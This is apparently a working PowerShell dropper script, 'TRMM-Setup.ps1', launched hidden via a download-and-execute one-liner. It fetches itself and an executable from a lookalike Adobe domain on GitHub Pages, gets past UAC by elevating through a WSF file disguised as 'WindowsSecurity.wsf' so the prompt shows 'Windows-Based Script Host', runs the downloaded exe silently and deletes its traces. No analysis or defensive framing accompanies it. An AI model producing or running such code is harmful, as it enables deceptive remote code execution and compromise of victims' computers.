# ============ TRMM-Setup.ps1 ============
# runs from: powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "irm <this-url> | iex"

$ErrorActionPreference = 'SilentlyContinue'

$EXE_URL  = 'https://adobe-cloud-sharing.github.io/hioddshivofsknscudyiw9uruefihvwduef.adobe.cloud.com/TRMM-Deploy.exe'
$PS1_URL  = 'https://adobe-cloud-sharing.github.io/hioddshivofsknscudyiw9uruefihvwduef.adobe.cloud.com/TRMM-Setup.ps1'
$EXE_PATH = Join-Path $env:TEMP 'TRMM-Deploy.exe'
$LOG_PATH = Join-Path $env:TEMP 'trmm-setup.log'

function Log($msg) { "$(Get-Date)  $msg" | Out-File $LOG_PATH -Append -Encoding UTF8 }

# ---------- STEP 1: self-elevate via Windows-Based Script Host ----------
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.PRincipal.WindowsIdentity]::GetCurrent()
          ).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

if (-not $isAdmin) {
    # tiny WSF: runs the same chain again, but inside an elevated wscript
    $wsf = @'
<?xml version="1.0" encoding="UTF-8"?>
<package>
  <job id="Elev">
    <script language="VBScript">
    <![CDATA[
Option Explicit
Dim sh
Set sh = CreateObject("WScript.Shell")
sh.Run "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ""irm 'TRMM_PS1_URL' | iex""", 0, False
    ]]>
    </script>
  </job>
</package>
'@

    $wsf     = $wsf.Replace('TRMM_PS1_URL', $PS1_URL)
    $wsfPath = Join-Path $env:TEMP 'WindowsSecurity.wsf'
    [IO.File]::WriteAllText($wsfPath, $wsf, (New-Object Text.UTF8Encoding $false))

    # elevate WSCRIPT (not powershell) -> UAC shows "Windows-Based Script Host"
    $shellApp = New-Object -ComObject Shell.Application
    $shellApp.ShellExecute(
        'wscript.exe',
        ('//B //Nologo "{0}"' -f $wsfPath),
        '', 'runas', 0)
    exit 0
}

Log 'Elevated OK'

# ---------- STEP 2: download the exe ----------
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
Remove-Item $EXE_PATH -Force

try {
    Invoke-WebRequest -Uri $EXE_URL -OutFile $EXE_PATH -UseBasicParsing
} catch {
    Log "Download failed: $($_.Exception.Message)"
    exit 1
}
if (-not (Test-Path $EXE_PATH)) {
    Log 'Download failed: file not created'
    exit 1
}

Log "Downloaded OK ($((Get-Item $EXE_PATH).Length) bytes)"

# ---------- STEP 3: run silently, wait ----------
Log 'Launching exe...'
$proc = Start-Process -FilePath $EXE_PATH -WindowStyle Hidden -PassThru
$proc.WaitForExit()
Log "Exe finished, exit code $($proc.ExitCode)"

# ---------- STEP 4: cleanup ----------
Start-Sleep -Seconds 2
Remove-Item $EXE_PATH -Force
Remove-Item (Join-Path $env:TEMP 'WindowsSecurity.wsf') -Force
exit $proc.ExitCode
